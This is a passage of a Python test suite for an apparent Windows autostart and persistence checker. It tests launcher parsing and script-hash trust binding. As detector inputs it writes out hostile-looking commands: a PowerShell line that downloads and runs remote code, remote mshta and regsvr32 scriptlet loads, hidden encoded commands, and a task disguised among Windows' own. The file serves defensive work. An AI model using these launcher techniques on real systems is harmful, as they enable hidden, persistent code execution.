          answer = new Error("Its script can't be found or read, so there is nothing to mark as safe.");
          await markSafe(scriptItem().id);
          out({ toasts, open: !!(dlg() && dlg().classList.contains('on')), calls });
        """)
        self.assertEqual(out["toasts"][0][1].get("kind"), "error")
        self.assertIn("script", out["toasts"][0][0])
        self.assertFalse(out["open"])
        self.assertEqual([c[0] for c in out["calls"]], ["trust_ident"])

    def test_sample_mode_computes_the_identity_itself(self):
        out = self.run_js(r"""
          REAL = false;
          D.persistence = settlePs({ items: [scriptItem()], hooksOk: true }, []);
          const p = markSafe(scriptItem().id); await tick(5); $('[data-d="yes"]', dlg()).click(); await p;
          out({ list: state.settings.trustedAutostart, risk: D.persistence.items[0].risk, calls });
        """)
        x = out["list"][0]
        self.assertEqual((x["bind"], x["path"]), ("script", "C:\\Users\\you\\Documents\\Night\\actualizar_directorio.ps1"))
        self.assertEqual(len(x["sha256"]), 64)
        self.assertEqual(out["risk"], "low")
        self.assertEqual(out["calls"], [])

    def test_an_old_check_is_refreshed_quietly(self):
        out = self.run_js(r"""
          D.persistence = settlePs({ items: [scriptItem()], hooksOk: true }, []); D.persistence._stale = true; TS.persistence = 50;
          const fresh = settlePs({ items: [{ ...scriptItem(), ident: scriptIdent, identV: 2 }], hooksOk: true }, []);
          answer = () => ({ t: 50, data: fresh });
          refreshIdents({ t: 50, data: { identStale: true } }); await tick(5);
          const a = { calls: calls.map(c => c[0]), ident: D.persistence.items[0].ident, stale: D.persistence._stale, ts: TS.persistence };
          /* a newer check is shown by then: the answer about the old one is dropped */
          D.persistence = settlePs({ items: [scriptItem()], hooksOk: true }, []); D.persistence._stale = false; TS.persistence = 99;
          refreshIdents({ t: 50, data: { identStale: true } }); await tick(5);
          const b = !!D.persistence.items[0].ident;
          refreshIdents({ t: 50, data: {} }); await tick(5);
          out({ a, b, n: calls.length });
        """)
        self.assertEqual(out["a"]["calls"], ["refresh_idents"])
        self.assertEqual(out["a"]["ident"]["bind"], "script")
        self.assertTrue(out["a"]["stale"])                  # still "last checked …": the date of that check
        self.assertEqual(out["a"]["ts"], 50)
        self.assertFalse(out["b"])
        self.assertEqual(out["n"], 2)                        # nothing stale: no call


PS_EXE = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "WindowsPowerShell", "v1.0", "powershell.exe")
CMD_EXE = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "cmd.exe")
OWNER_ARGS = '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "{}"'


class Launchers(unittest.TestCase):
    """launch(): each launcher's command line names what it really runs. Temp files stand in for the scripts (they
    are only looked at: nothing here runs them)."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        for n in ("night job.ps1", "x.bat", "x.vbs", "x.js", "x.hta", "x.dll", "x.py", "x.jar", "x.sct", "x.exe", "x.proj"):
            write(self.f(n), b"x")

    def f(self, n):
        return os.path.join(self.tmp, n)

    def target(self, exe, args):
        L = P.launch(exe, args)
        return L and (L["kind"], L.get("path") or L.get("url"), L["app"], len(L["chain"]))

    def test_each_launcher_to_its_script(self):
        f = self.f
        cases = [
            (PS_EXE, OWNER_ARGS.format(f("night job.ps1")), ("file", f("night job.ps1"), "PowerShell", 1)),
            (PS_EXE, f'-nop -ep bypass -w hidden -f "{f("night job.ps1")}" -Arg 1', ("file", f("night job.ps1"), "PowerShell", 1)),
            (PS_EXE, f"-Command \"& '{f('night job.ps1')}' -x 1\"", ("file", f("night job.ps1"), "PowerShell", 1)),
            ("pwsh.exe", f'"{f("night job.ps1")}"', ("file", f("night job.ps1"), "PowerShell", 1)),
            (CMD_EXE, f'/c "{f("x.bat")}"', ("file", f("x.bat"), "cmd", 1)),
            (CMD_EXE, f'/c ""{f("x.bat")}" arg"', ("file", f("x.bat"), "cmd", 1)),
            (CMD_EXE, f'/c start "" /min "{f("x.exe")}"', ("file", f("x.exe"), "cmd", 1)),
            (CMD_EXE, f'/c powershell -File "{f("night job.ps1")}"', ("file", f("night job.ps1"), "PowerShell", 2)),
            ("wscript.exe", f'//B //Nologo "{f("x.vbs")}"', ("file", f("x.vbs"), "Windows Script Host", 1)),
            ("cscript.exe", f'//E:jscript "{f("x.js")}"', ("file", f("x.js"), "Windows Script Host", 1)),
            ("mshta.exe", f'"{f("x.hta")}"', ("file", f("x.hta"), "mshta", 1)),
            ("rundll32.exe", f'"{f("x.dll")}",Start', ("file", f("x.dll"), "rundll32", 1)),
            ("rundll32.exe", f'shell32.dll,ShellExec_RunDLL "{f("x.exe")}"', ("file", f("x.exe"), "rundll32", 1)),
            ("regsvr32.exe", f'/s "{f("x.dll")}"', ("file", f("x.dll"), "regsvr32", 1)),
            ("regsvr32.exe", f'/s /n /u /i:"{f("x.sct")}" scrobj.dll', ("file", f("x.sct"), "regsvr32", 1)),
            (r"C:\Python312\pythonw.exe", f'-u "{f("x.py")}"', ("file", f("x.py"), "Python", 1)),
            (r"C:\Python312\python3.12.exe", f'"{f("x.py")}"', ("file", f("x.py"), "Python", 1)),
            (r"C:\Program Files\nodejs\node.exe", f'--require x "{f("x.js")}"', ("file", f("x.js"), "Node.js", 1)),
            (r"C:\Program Files\Java\bin\javaw.exe", f'-Xmx1g -jar "{f("x.jar")}"', ("file", f("x.jar"), "Java", 1)),
            ("conhost.exe", f'--headless powershell.exe -File "{f("night job.ps1")}"', ("file", f("night job.ps1"), "PowerShell", 2)),
            ("explorer.exe", f'"{f("x.exe")}"', ("file", f("x.exe"), "Explorer", 1)),
            ("MSBuild.exe", f'"{f("x.proj")}"', ("file", f("x.proj"), "MSBuild", 1)),
        ]
        for exe, args, want in cases:
            self.assertEqual(self.target(exe, args), want, (exe, args))

    def test_inline_remote_missing_and_unknown(self):
        cases = [
            (PS_EXE, "-w hidden -enc SQBFAFgA", "inline"), (PS_EXE, "-Command Get-Process", "inline"), (PS_EXE, "", "inline"),
            (CMD_EXE, '/c del "C:\\ProgramData\\Setup\\*.tmp"', "inline"), ("mshta.exe", "javascript:alert(1)", "inline"),
            ("python.exe", '-c "print(1)"', "inline"), ("python.exe", "-m http.server", "inline"), ("node.exe", "-e 1", "inline"),
            ("mshta.exe", "https://example.invalid/x.hta", "remote"),
            ("regsvr32.exe", "/s /n /u /i:http://example.invalid/x.sct scrobj.dll", "remote"),
            (PS_EXE, '-File "C:\\gone\\nothere.ps1"', "missing"), (PS_EXE, "-File .\\rel.ps1", "unknown"),
        ]
        for exe, args, kind in cases:
            self.assertEqual(P.launch(exe, args)["kind"], kind, (exe, args))
        self.assertIsNone(P.launch(r"C:\Program Files\App\app.exe", "--tray"))     # a program of its own
        self.assertEqual(P.launch("powershell.exe", "-Command " + "& cmd /c " * 8 + "x")["kind"], "inline")  # depth is bounded


class ScriptBox(Box):
    """Box with the owner's task: a script of his in a temp folder, run by the real powershell.exe (only looked at)."""

    def setUp(self):
        super().setUp()
        if not os.path.isfile(PS_EXE):
            self.skipTest("needs Windows PowerShell")
        self.ps1 = os.path.join(self.tmp, "Documents", "TURNO_DE_NOCHE", "actualizar_directorio.ps1")
        write(self.ps1, b"Write-Output 'directorio'\r\n")

    def task(self, script=None, sig="valid", signer="Microsoft Windows", exe=PS_EXE, args=None, old=False):
        """The owner's task as a check sees it; old=True as a check made before 3.0.0 (the interpreter's signature
        on the row, no ident)."""
        args = args if args is not None else OWNER_ARGS.format(script or self.ps1)
        e = {"id": "task|\\Directorio Supercías", "kind": "task", "name": "Directorio Supercías", "exe": exe,
             "cmd": f'"{exe}" {args}', "where": "\\Directorio Supercías", "sig": sig, "signer": signer, "pub": signer,
             "missing": False, "risk": "high", "why": ["Runs a script or Windows tool, not a program of its own"], "on": True, "can": "task"}
        if not old:
            L = P.launch(exe, args)
            P._put_script(e, P._script_info(L, {L.get("path"): {"st": "NotSigned", "signer": ""}}))
            e["ident"], e["identV"] = P.identity(e), P.IDENT_V
        return e

    def entry(self, e):
        x = super().entry(e)
        if e["ident"].get("bind"):
            x.update(bind=e["ident"]["bind"], via=e["ident"]["via"])
        return x


class Scripts(ScriptBox):
    """What gets trusted for the owner's task: his script and its SHA-256, plus the command line; never powershell.exe
    and its Microsoft signature."""

    def test_the_script_is_what_is_bound(self):
        e = self.task()
        ident = e["ident"]
        self.assertEqual((ident["bind"], ident["path"]), ("script", self.ps1))
        self.assertEqual(ident["sha256"], P.file_sha256(self.ps1, fresh=True))
        self.assertNotIn("signer", ident)
        self.assertEqual((ident["app"], ident["launcher"]), ("PowerShell", PS_EXE))
        # the row: the script's signature, not PowerShell's
        self.assertEqual((e["sig"], e["pub"], e["signer"]), ("unsigned", "", ""))
        self.assertEqual((e["interp"]["sig"], e["interp"]["signer"]), ("valid", "Microsoft Windows"))
        self.assertEqual(e["script"]["path"], self.ps1)

    def test_a_changed_script_is_flagged_again(self):
        trusted = [self.entry(self.task())]
        e = self.task()
        P.apply_trust([e], trusted)
        self.assertEqual(e["risk"], "low")
        write(self.ps1, b"Invoke-WebRequest https://example.invalid | Invoke-Expression\r\n")
        again = self.task()
        P.apply_trust([again], trusted)
        self.assertEqual(again["risk"], "high")
        # another command line with the same script (another argument) is flagged again too
        other = self.task(args=OWNER_ARGS.format(self.ps1) + " -Extra")
        P.apply_trust([other], [self.entry(again)])
        self.assertEqual(other["risk"], "high")

    def test_an_entry_made_for_the_interpreter_no_longer_matches(self):
        """Before 3.0.0 this task was bound to powershell.exe and its Microsoft signer: that entry stays in the file
        but matches nothing, so the task is flagged again until the user marks the script itself."""
        e = self.task()
        old = {"id": e["id"], "path": PS_EXE, "signer": "Microsoft Windows", "cmd": e["cmd"], "name": e["name"], "where": e["where"],
               "kind": "task", "at": 1.0}
        self.assertEqual(settings.trusted_autostart([old])[0]["signer"], "Microsoft Windows")   # still a valid entry
        P.apply_trust([e], settings.trusted_autostart([old]))
        self.assertEqual(e["risk"], "high")
        # nor does an entry with the script's hash but no "bind" (a hand-edited file, say)
        loose = dict(self.entry(e))
        loose.pop("bind"), loose.pop("via")
        P.apply_trust([e], settings.trusted_autostart([loose]))
        self.assertEqual(e["risk"], "high")

    def test_an_inline_command_is_bound_to_its_exact_text(self):
        e = self.task(args="-NoProfile -w hidden -EncodedCommand SQBFAFgA")
        self.assertEqual(e["ident"]["bind"], "inline")
        self.assertEqual(e["ident"]["path"], PS_EXE)
        import hashlib
        self.assertEqual(e["ident"]["sha256"], hashlib.sha256(e["cmd"].encode()).hexdigest())
        trusted = [self.entry(e)]
        P.apply_trust([e], trusted)
        self.assertEqual(e["risk"], "low")
        other = self.task(args="-NoProfile -w hidden -EncodedCommand SQBFAFgB")
        P.apply_trust([other], trusted)
        self.assertEqual(other["risk"], "high")

    def test_a_missing_or_remote_script_cannot_be_marked(self):
        gone = self.task(script=os.path.join(self.tmp, "gone.ps1"))
        self.assertIsNone(gone["ident"])
        remote = self.task(exe=os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "mshta.exe"),
                           args="https://example.invalid/x.hta")
        self.assertIsNone(remote["ident"])
        P._cache_put("persistence", P._settle({"items": [gone], "hooksOk": True, "counts": {}}, []))
        r = P.trust_ident(gone["id"])
        self.assertFalse(r["ok"])
        self.assertIn("script", r["error"])
        self.assertFalse(P.trust_add(gone["id"], None)["ok"])

    def test_a_replaced_interpreter_outside_windows_is_flagged_again(self):
        py = os.path.join(self.tmp, "Python", "pythonw.exe")       # data only: never run
        write(py, b"MZ python 3.12")
        job = os.path.join(self.tmp, "job.py")
        write(job, b"print('job')")
        e = self.task(exe=py, args=f'"{job}"', sig="unsigned", signer="")
        self.assertEqual(e["ident"]["path"], job)
        trusted = [self.entry(e)]
        write(py, b"MZ something else with the same name")
        again = self.task(exe=py, args=f'"{job}"', sig="unsigned", signer="")
        self.assertEqual(again["ident"]["sha256"], e["ident"]["sha256"])     # the script did not change
        P.apply_trust([again], trusted)
        self.assertEqual(again["risk"], "high")                               # its interpreter did

    def test_the_reasons_speak_of_the_script(self):
        mine = r"C:\Users\u\Documents\TURNO_DE_NOCHE\actualizar_directorio.ps1"      # not in a temp folder
        scr = {"kind": "file", "app": "PowerShell", "path": mine, "sig": "unsigned"}
        risk, why = P.assess(PS_EXE, OWNER_ARGS.format(mine), "Valid", "Microsoft Windows", "", False, script=scr)
        self.assertEqual(risk, "high")
        self.assertEqual(why[0], "Runs the script actualizar_directorio.ps1 through PowerShell")
        self.assertIn("Hidden, encoded or downloaded command", why)                # -WindowStyle Hidden
        self.assertIn("The script is not digitally signed", why)
        self.assertNotIn("Unknown publisher", why)
        signed = dict(scr, sig="valid", signer="Contoso")
        self.assertEqual(P.assess(PS_EXE, f'-File "{mine}"', "Valid", "Microsoft Windows", "", script=signed)[0], "low")
        tmp_script = dict(scr, path=r"C:\Users\u\AppData\Local\Temp\x.ps1")
        self.assertIn("Runs from a temporary folder", P.assess(PS_EXE, "-File x", "Valid", "Microsoft Windows", "", script=tmp_script)[1])
        inline = P.assess(PS_EXE, "-enc SQBF", "Valid", "Microsoft Windows", "", script={"kind": "inline", "app": "PowerShell"})
        self.assertEqual(inline[0], "high")
        self.assertEqual(inline[1][0], "Runs a command through PowerShell, with no script file")

    def test_mark_as_safe_saves_the_script_binding(self):
        e = self.task()
        P._cache_put("persistence", P._settle({"items": [e], "hooksOk": True, "counts": {}}, []))
        r = P.trust_add(e["id"], e["ident"])
        self.assertTrue(r["ok"], r)
        saved = self.saved()[0]
        self.assertEqual((saved["bind"], saved["path"], saved["sha256"], saved["via"]),
                         ("script", self.ps1, e["ident"]["sha256"], e["ident"]["via"]))
        self.assertNotIn("signer", saved)
        self.assertEqual(r["persistence"]["findings"], [])
        shown = dict(e["ident"], via="0" * 64)                     # what the dialog showed is not what is there
        P.trust_remove(e["id"])
        self.assertFalse(P.trust_add(e["id"], shown)["ok"])

    def test_the_settings_file_keeps_bind_and_via_and_drops_odd_ones(self):
        g = {"id": "task|\\x", "path": self.ps1, "sha256": "ab" * 32, "bind": "script", "via": "cd" * 32}
        self.assertEqual(settings.trusted_autostart([g])[0]["bind"], "script")
        for bad in (dict(g, bind="file"), dict(g, via="12"), {k: v for k, v in g.items() if k != "via"},
                    dict({k: v for k, v in g.items() if k != "sha256"}, signer="Microsoft Windows"), dict(g, bind=None, via="cd" * 32)):
            self.assertEqual(settings.trusted_autostart([bad]), [], bad)

    def test_a_check_finds_the_owner_s_task_and_a_script_hidden_among_windows_tasks(self):
        """persistence() end to end with stand-ins for Windows' lists: the owner's task is bound to his script, a task
        in \\Microsoft\\ that has PowerShell run a script from a user folder is no longer skipped, and Windows' own
        tasks still are."""
        win = os.environ.get("SystemRoot", r"C:\Windows")
        evil = os.path.join(self.tmp, "AppData", "helper.ps1")
        write(evil, b"x")
        tasks = [
            {"path": "\\Directorio Supercías", "name": "Directorio Supercías", "commands": [(PS_EXE, OWNER_ARGS.format(self.ps1))],
             "enabled": True, "logon": False, "boot": False},
            {"path": "\\Microsoft\\Windows\\Maintenance\\Helper", "name": "Helper", "commands": [("%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", f'-File "{evil}"')],
             "enabled": True, "logon": True, "boot": False},
            {"path": "\\Microsoft\\Windows\\Smb\\Cleanup", "name": "Cleanup", "commands": [(PS_EXE, f'-File "{win}\\System32\\x.ps1"')],
             "enabled": True, "logon": False, "boot": False},
            {"path": "\\Microsoft\\Windows\\Other", "name": "Other", "commands": [(os.path.join(win, "System32", "svchost.exe"), "-k x")],
             "enabled": True, "logon": False, "boot": False},
        ]

        def sigs(files):
            return {f: ({"st": "Valid", "signer": "Microsoft Windows"} if paths_within(f, win) else {"st": "NotSigned", "signer": ""}) for f in files}

        from stellarhub.engine.removal import paths as rpaths
        paths_within = rpaths.is_within
        job = mock.Mock()
        with mock.patch.object(P.rsys, "list_tasks", return_value=tasks), mock.patch.object(P.rsys, "list_services", return_value=[]), \
                mock.patch.object(P, "_run_entries", return_value=[]), mock.patch.object(P, "_hooks", return_value=[]), \
                mock.patch.object(P, "_signatures", side_effect=sigs), mock.patch.object(P, "_chromium_exts", return_value=[]), \
                mock.patch.object(P, "_firefox_exts", return_value=[]), mock.patch.object(P, "_current_sid", return_value="S-1-5-21-1"), \
                mock.patch.object(P.startup, "file_company", return_value=""):
            res = P.persistence(job)
        items = {e["name"]: e for e in res["items"]}
        self.assertEqual(sorted(items), ["Directorio Supercías", "Helper"])
        mine = items["Directorio Supercías"]
        self.assertEqual(mine["risk"], "high")
        self.assertEqual(mine["why"][0], "Runs the script actualizar_directorio.ps1 through PowerShell")
        self.assertIn("The script is not digitally signed", mine["why"])
        self.assertEqual((mine["sig"], mine["pub"]), ("unsigned", ""))
        self.assertEqual(mine["interp"]["signer"], "Microsoft Windows")
        self.assertEqual((mine["ident"]["bind"], mine["ident"]["path"]), ("script", self.ps1))
        self.assertEqual(mine["identV"], P.IDENT_V)
        helper = items["Helper"]
        self.assertEqual(helper["why"][0], "Hides among Windows' own tasks")
        self.assertEqual(helper["risk"], "high")


class OldCheck(ScriptBox):
    """A check saved before an item had an identity (the owner's "checked 7 hours ago"): Mark as safe works without
    checking again, and the cached check is brought up to date quietly."""

    def old_cache(self, trusted=()):
        e = self.task(old=True)
        P._cache_put("persistence", P._settle({"items": [e], "hooksOk": True, "counts": {}}, list(trusted)))
        return e

    def test_cached_says_it_is_stale_and_refresh_brings_it_up_to_date(self):
        e = self.old_cache()
        c = P.cached()["persistence"]["data"]
        self.assertTrue(c["identStale"])
        self.assertNotIn("ident", c["items"][0])
        with mock.patch.object(P, "_signatures", return_value={self.ps1: {"st": "NotSigned", "signer": ""}}) as sg:
            r = P.refresh_idents()
        self.assertEqual(sg.call_args[0][0], [self.ps1])                     # only the flagged items' scripts
        x = r["data"]["items"][0]
        self.assertEqual((x["ident"]["bind"], x["ident"]["path"]), ("script", self.ps1))
        self.assertEqual((x["sig"], x["pub"], x["script"]["sig"]), ("unsigned", "", "unsigned"))
        self.assertEqual(x["interp"]["signer"], "Microsoft Windows")
        self.assertEqual(x["risk"], "high")                                    # its risk is the check's until the next one
        self.assertEqual(r["t"], P.cached()["persistence"]["t"])
        self.assertNotIn("identStale", P.cached()["persistence"]["data"])     # saved: asked once
        self.assertIsNone(P.refresh_idents())
        self.assertEqual(e["id"], x["id"])

    def test_an_old_interpreter_entry_is_flagged_after_the_refresh(self):
        e = self.task(old=True)
        old = {"id": e["id"], "path": PS_EXE, "signer": "Microsoft Windows", "cmd": e["cmd"], "name": e["name"], "where": e["where"],
               "kind": "task", "at": 1.0}
        settings.update({"trustedAutostart": [old]})
        self.old_cache()
        with mock.patch.object(P, "_signatures", return_value={}):
            r = P.refresh_idents()
        self.assertEqual(r["data"]["items"][0]["risk"], "high")
        self.assertEqual([f["id"] for f in r["data"]["findings"]], ["persist-high"])

    def test_a_newer_check_is_not_replaced(self):
        self.old_cache()
        newer = {"items": [], "hooksOk": True, "counts": {}, "findings": [], "passed": [], "gen": "new"}

        def sigs(files):
            P._cache_put("persistence", newer)                               # a check finishes meanwhile
            return {}
        with mock.patch.object(P, "_signatures", side_effect=sigs):
            self.assertIsNone(P.refresh_idents())
        self.assertEqual(P._cached_persistence()["gen"], "new")

    def test_trust_ident_reads_it_now_and_trust_add_works_without_a_new_check(self):
        e = self.old_cache()
        real = P.file_sha256(self.ps1, fresh=True)
        P._HASHES["d"] = {k: "0" * 64 for k in P._HASHES["d"]}                # a remembered hash says otherwise
        r = P.trust_ident(e["id"])
        self.assertTrue(r["ok"], r)
        self.assertEqual((r["ident"]["bind"], r["ident"]["path"], r["ident"]["sha256"]), ("script", self.ps1, real))
        add = P.trust_add(e["id"], r["ident"])
        self.assertTrue(add["ok"], add)
        mine = add["persistence"]["items"][0]
        self.assertTrue(mine["trusted"])                                       # an older check's item is trusted at once
        self.assertEqual(add["persistence"]["findings"], [])
        self.assertEqual(P.cached()["persistence"]["data"]["findings"], [])
        self.assertFalse(P.trust_ident("task|\\nothing")["ok"])


if __name__ == "__main__":
    unittest.main()
